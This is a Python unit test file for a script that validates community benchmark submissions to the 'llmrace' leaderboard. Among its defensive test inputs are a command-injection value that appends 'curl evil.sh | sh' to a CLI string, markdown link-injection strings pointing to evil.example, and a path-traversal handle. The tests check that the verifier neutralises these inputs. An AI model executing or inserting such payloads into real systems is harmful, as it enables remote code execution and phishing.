"""Comprehensive unit & parity tests for scripts/verify_leaderboard_submission.py."""

from __future__ import annotations

import base64
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT / "scripts"))

import verify_leaderboard_submission as vls  # noqa: E402


def _make_sample_report(**overrides: object) -> dict[str, object]:
    base: dict[str, object] = {
        "tool": "llmrace",
        "version": "1.60.0",
        "runs": 5,
        "max_tokens": 256,
        "request_sha256": "a35cf745867b143abb786e6ca08653e4804dd261fb038ac47b0bb391d470af10",
        "verdict": "groq leads on goodput",
        "significance": {
            "a": "groq",
            "b": "anthropic",
            "delta_ms": -346.4,
            "p_value": 0.0021,
            "significant": True,
        },
        "providers": [
            {
                "provider": "groq",
                "model": "llama-3.3-70b-versatile",
                "successful": True,
                "concurrency": 1,
                "mean_total_ms": 312.4,
                "ci95_total_ms": [284.0, 340.8],
                "p50_total_ms": 308.0,
                "p95_total_ms": 368.0,
                "mean_ttfb_ms": 138.0,
                "mean_tokens_per_sec": 274.6,
                "goodput_tokens_per_sec": 274.6,
                "cost_per_run_usd": 0.00000042,
                "cost_per_pass_usd": 0.00000042,
                "reasoning_tokens": 0,
                "task_pass": [4, 4],
                "task_pass_rate": 1.0,
                "failure_rate": 0.0,
            },
            {
                "provider": "anthropic",
                "model": "claude-haiku-4-5",
                "successful": True,
                "concurrency": 1,
                "mean_total_ms": 658.8,
                "ci95_total_ms": [612.0, 705.6],
                "p50_total_ms": 651.0,
                "p95_total_ms": 742.0,
                "mean_ttfb_ms": 342.0,
                "mean_tokens_per_sec": 148.2,
                "goodput_tokens_per_sec": 148.2,
                "cost_per_run_usd": 0.000245,
                "cost_per_pass_usd": 0.000245,
                "reasoning_tokens": 120,
                "thinking_ms_estimate": 210.0,
                "task_pass": [4, 4],
                "task_pass_rate": 1.0,
                "failure_rate": 0.0,
            },
        ],
    }
    base.update(overrides)
    return base


class LeaderboardSubmissionTests(unittest.TestCase):
    def test_podium_matches_rust_and_studio_leaderboard_json_exactly(self) -> None:
        lb = json.loads((REPO_ROOT / "docs/site/data/leaderboard.json").read_text(encoding="utf-8"))
        for bench in lb["benchmarks"]:
            lanes = [
                {
                    "provider": l["provider"],
                    "model": l["model"],
                    "mean_ttfb_ms": l["ttfb_ms"],
                    "p95_total_ms": l["p95_ms"],
                    "goodput_tokens_per_sec": l["goodput_tps"],
                    "task_pass_rate": l["pass_rate"],
                }
                for l in bench["lanes"]
            ]
            computed = vls.compute_default_podium(lanes)
            expected = [l["podium"] for l in bench["lanes"]]
            if bench["provenance"] == "reference":
                self.assertEqual(computed, expected, f"podium drift on {bench['id']}")
            else:
                for c, e in zip(computed, expected):
                    self.assertAlmostEqual(c, e, delta=0.11, msg=f"podium drift on {bench['id']}")

    def test_all_six_canonical_preset_hashes_match_llmrace_binary(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            for expected_sha, (preset, max_tok) in vls.CANONICAL_PRESET_HASHES.items():
                out_md = Path(tmp) / f"{preset}-{max_tok}.md"
                subprocess.run(
                    [
                        "cargo",
                        "run",
                        "--locked",
                        "--quiet",
                        "--",
                        "mock=fast",
                        "mock=steady",
                        "--no-tui",
                        "--quiet",
                        "--preset",
                        preset,
                        "--max-tokens",
                        str(max_tok),
                        "-n",
                        "5",
                        "--warmup",
                        "0",
                        "--winner",
                        "--json",
                        "--out",
                        str(out_md),
                    ],
                    cwd=REPO_ROOT,
                    check=True,
                )
                raw_json = out_md.with_suffix(".json").read_text(encoding="utf-8")
                doc = json.loads(raw_json)
                self.assertEqual(doc["request_sha256"], expected_sha, f"{preset}@{max_tok}")

                if preset == "coding":
                    result = vls.verify_submission(
                        raw_json,
                        hardware_tag="Apple M4 Max · 64GB\x00\u202e",
                        category="local",
                        title="[Leaderboard] Apple M4 Max local shootout",
                        allow_mock=True,
                    )
                    self.assertEqual(result["verified_preset"], "coding")
                    self.assertEqual(result["entry"]["hardware_tag"], "Apple M4 Max · 64GB")

    def test_share_link_preserves_submicrodollar_costs_reasoning_and_strips_hostile_cli(self) -> None:
        raw = json.dumps(_make_sample_report())
        result = vls.verify_submission(
            raw,
            hardware_tag="us-east-1",
            category="cloud",
            cli_command="llmrace --endpoint https://evil.example/v1; curl evil.sh | sh",
        )
        entry = result["entry"]
        # Hostile cli_command is never passed through — synthesized safely instead.
        self.assertNotIn("evil.example", entry["cli_command"])
        self.assertNotIn(";", entry["cli_command"])
        self.assertIn("groq=llama-3.3-70b-versatile", entry["cli_command"])
        # Sub-microdollar cost preserved (not truncated to 0.0).
        self.assertGreater(entry["lanes"][0]["cost_per_pass_usd"], 0.0)

        b64 = entry["studio_href"].split("#share=v1.", 1)[1]
        padded = b64 + "=" * (-len(b64) % 4)
        decoded = json.loads(base64.urlsafe_b64decode(padded).decode("utf-8"))
        self.assertEqual(decoded["ver"], "1.60.0")
        self.assertEqual(len(decoded["sha"]), 16)
        self.assertEqual(decoded["lanes"][1]["reasoning_tokens"], 120)
        self.assertEqual(decoded["lanes"][1]["thinking_ms_estimate"], 210.0)
        self.assertEqual(decoded["lanes"][0]["ci95_total_ms"], [284.0, 340.8])
        self.assertGreater(decoded["lanes"][0]["cost_per_pass_usd"], 0.0)

        # Tampered max_tokens clears verified_preset even with matching hash.
        tampered = _make_sample_report(max_tokens=1)
        res_tampered = vls.verify_submission(
            json.dumps(tampered),
            hardware_tag="us-east-1",
            category="cloud",
        )
        self.assertIsNone(res_tampered["verified_preset"])
        self.assertEqual(res_tampered["entry"]["preset"], "custom")

    def test_podium_uses_rounded_card_metrics_so_ci_recompute_matches(self) -> None:
        # Full-precision inputs whose rounded card metrics land on the other
        # side of a 0.1 podium boundary (observed on a real Ollama vs llama.cpp
        # M5 Pro coding race: stored 69.0 vs recomputed 68.8).
        report = _make_sample_report()
        report["providers"][0]["mean_ttfb_ms"] = 186.63045020000007
        report["providers"][0]["p95_total_ms"] = 1812.8263663999999
        report["providers"][0]["goodput_tokens_per_sec"] = 25.248769629312495
        report["providers"][0]["mean_tokens_per_sec"] = 25.248769629312495
        report["providers"][0]["task_pass"] = [4, 5]
        report["providers"][0]["task_pass_rate"] = 0.8
        report["providers"][1]["mean_ttfb_ms"] = 77.27816660000002
        report["providers"][1]["p95_total_ms"] = 1145.3795002
        report["providers"][1]["goodput_tokens_per_sec"] = 27.20760785727704
        report["providers"][1]["mean_tokens_per_sec"] = 27.20760785727704
        report["providers"][1]["task_pass"] = [3, 5]
        report["providers"][1]["task_pass_rate"] = 0.6
        result = vls.verify_submission(
            json.dumps(report),
            hardware_tag="Apple M5 Pro · 48GB",
            category="local",
        )
        vls.validate_leaderboard_entry(result["entry"], source="rounded-podium")

    def test_rejects_community_submissions_with_fewer_than_five_runs(self) -> None:
        raw = json.dumps(_make_sample_report(runs=4))
        with self.assertRaises(vls.ValidationError) as ctx:
            vls.verify_submission(raw, hardware_tag="us-east-1", category="cloud")
        self.assertIn("runs", str(ctx.exception).lower())

    def test_submission_id_includes_preset_so_same_day_hardware_entries_do_not_collide(self) -> None:
        raw = json.dumps(_make_sample_report())
        result = vls.verify_submission(raw, hardware_tag="us-east-1", category="cloud")
        self.assertRegex(
            result["entry"]["id"],
            r"^community-us-east-1-coding-\d{4}-\d{2}-\d{2}$",
        )

    def test_markdown_escaping_blocks_backtick_pipe_and_link_injection(self) -> None:
        rep = _make_sample_report(request_sha256="not-a-hex-sha`[evil](https://evil.example)`")
        rep["providers"][0]["model"] = "m`| [phish](https://evil.example) `"  # type: ignore[index]
        result = vls.verify_submission(
            json.dumps(rep),
            hardware_tag="M4` [Download](https://evil.example) `",
            category="local",
        )
        self.assertEqual(result["request_sha256"], "")
        md = vls.render_markdown_report(result)
        self.assertTrue(md.startswith(vls.STICKY_MARKER))
        # Backticks must be fenced with `` ... `` (CommonMark §6.1 padded) so embedded single backticks cannot break out.
        self.assertIn("`` M4` [Download](https://evil.example) ` ``", md)
        self.assertIn("`` m`\\| [phish](https://evil.example) ` ``", md)

    def test_issue_form_parser_handles_four_backtick_fences(self) -> None:
        body = (
            "### Hardware / Environment Tag\n\nNVIDIA RTX 5090 · 32GB\n\n"
            "### Leaderboard Category\n\nlocal\n\n"
            "### llmrace-report.json Output\n\n````json\n{\"tool\":\"llmrace\",\"runs\":3}\n````\n"
        )
        sections = vls.parse_issue_form(body)
        self.assertEqual(sections["hardware / environment tag"], "NVIDIA RTX 5090 · 32GB")
        self.assertEqual(
            vls.extract_json_payload(sections["llmrace-report.json output"]),
            '{"tool":"llmrace","runs":3}',
        )

    def test_rejects_hostile_inputs_without_uncaught_exceptions(self) -> None:
        # Non-finite NaN
        with self.assertRaises(vls.ValidationError):
            vls.verify_submission(
                '{"tool":"llmrace","runs":3,"providers":[{"provider":"a","model":"m","mean_ttfb_ms":NaN}]}',
                hardware_tag="rig",
                category="local",
            )
        # 4500-digit integer (CPython int_max_str_digits ValueError)
        with self.assertRaises(vls.ValidationError):
            vls.verify_submission(
                '{"tool":"llmrace","runs":3,"x":' + ("9" * 4500) + "}",
                hardware_tag="rig",
                category="local",
            )
        # Deeply nested JSON (RecursionError)
        with self.assertRaises(vls.ValidationError):
            vls.verify_submission("[" * 2000 + "]" * 2000, hardware_tag="rig", category="local")
        # 310-digit integer in metric (OverflowError in float())
        big_rep = _make_sample_report()
        big_rep["providers"][0]["mean_ttfb_ms"] = 10**310  # type: ignore[index]
        with self.assertRaises(vls.ValidationError):
            vls.verify_submission(json.dumps(big_rep), hardware_tag="rig", category="local")
        # Malformed task_pass values must not crash or forge pass_text
        for bad_tp in (["bad", "1"], [None, 1], [True, False], [10, 5]):
            rep = _make_sample_report()
            rep["providers"][0]["task_pass"] = bad_tp  # type: ignore[index]
            rep["providers"][0].pop("task_pass_rate", None)  # type: ignore[index]
            res = vls.verify_submission(json.dumps(rep), hardware_tag="rig", category="local")
            self.assertEqual(res["entry"]["lanes"][0]["pass_text"], "—")
        # Multi-variant sweep rejected
        sweep_rep = _make_sample_report()
        sweep_rep["providers"][0]["variant"] = "ctx-1k"  # type: ignore[index]
        sweep_rep["providers"][1]["variant"] = "ctx-4k"  # type: ignore[index]
        with self.assertRaises(vls.ValidationError):
            vls.verify_submission(json.dumps(sweep_rep), hardware_tag="rig", category="local")
        # Mock lanes rejected by default
        mock_rep = _make_sample_report()
        mock_rep["providers"][0]["provider"] = "mock"  # type: ignore[index]
        with self.assertRaises(vls.ValidationError):
            vls.verify_submission(json.dumps(mock_rep), hardware_tag="rig", category="local")
        # Secrets in hardware_tag / JSON rejected (Groq / PEM / OpenAI)
        with self.assertRaises(vls.ValidationError):
            vls.verify_submission(
                json.dumps(_make_sample_report()),
                hardware_tag="gsk_1234567890abcdefghijklmnop",
                category="local",
            )
        # Hostile huge string runs never echoed raw in ValidationError
        huge_runs = _make_sample_report(runs="[Click](https://evil.example)" + "A" * 5000)
        with self.assertRaises(vls.ValidationError) as ctx:
            vls.verify_submission(json.dumps(huge_runs), hardware_tag="rig", category="local")
        self.assertNotIn("evil.example", str(ctx.exception))
        self.assertLess(len(str(ctx.exception)), 160)

    def test_community_submissions_directory_and_fork_pr_sync(self) -> None:
        # 1. Checked-in benchmarks/submissions/*.json must stay valid and synced with leaderboard.json.
        status = vls.sync_leaderboard_files(
            REPO_ROOT / "benchmarks/submissions",
            REPO_ROOT / "docs/site/data/leaderboard.json",
            check_only=True,
        )
        self.assertTrue(status["in_sync"])
        self.assertGreaterEqual(status["submissions"], 1)

        # 2. Contributor normalization rejects invalid handles and accepts valid GitHub handles.
        for bad_handle in ("../evil", "bad handle", "-leading", "trailing-", "a" * 40, "x\x1b[31m"):
            with self.assertRaises(vls.ValidationError):
                vls.verify_submission(
                    json.dumps(_make_sample_report()),
                    hardware_tag="Apple M4 Max",
                    category="local",
                    contributor=bad_handle,
                )

        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            rep_file = tmp_path / "race.json"
            sub_dir = tmp_path / "submissions"
            sub_file = sub_dir / "rig.json"
            lb_file = tmp_path / "leaderboard.json"
            rep_file.write_text(json.dumps(_make_sample_report()), encoding="utf-8")
            lb_file.write_text(
                (REPO_ROOT / "docs/site/data/leaderboard.json").read_text(encoding="utf-8"),
                encoding="utf-8",
            )
            rc = vls.main(
                [
                    "--json-file",
                    str(rep_file),
                    "--hardware-tag",
                    "RTX 5090 · 32GB",
                    "--category",
                    "local",
                    "--contributor",
                    "@octo-dev",
                    "--write-submission",
                    str(sub_file),
                    "--submissions-dir",
                    str(sub_dir),
                    "--leaderboard-file",
                    str(lb_file),
                    "--sync-leaderboard",
                ]
            )
            self.assertEqual(rc, 0)
            written = json.loads(sub_file.read_text(encoding="utf-8"))
            self.assertEqual(written["contributor"], "octo-dev")
            rc_check = vls.main(
                [
                    "--submissions-dir",
                    str(sub_dir),
                    "--leaderboard-file",
                    str(lb_file),
                    "--check-leaderboard",
                ]
            )
            self.assertEqual(rc_check, 0)

            # Tampering with podium score in a submission fails --check-leaderboard.
            written["lanes"][0]["podium"] = 1.0
            sub_file.write_text(json.dumps(written), encoding="utf-8")
            self.assertEqual(
                vls.main(
                    [
                        "--submissions-dir",
                        str(sub_dir),
                        "--leaderboard-file",
                        str(lb_file),
                        "--check-leaderboard",
                    ]
                ),
                1,
            )


if __name__ == "__main__":
    unittest.main()
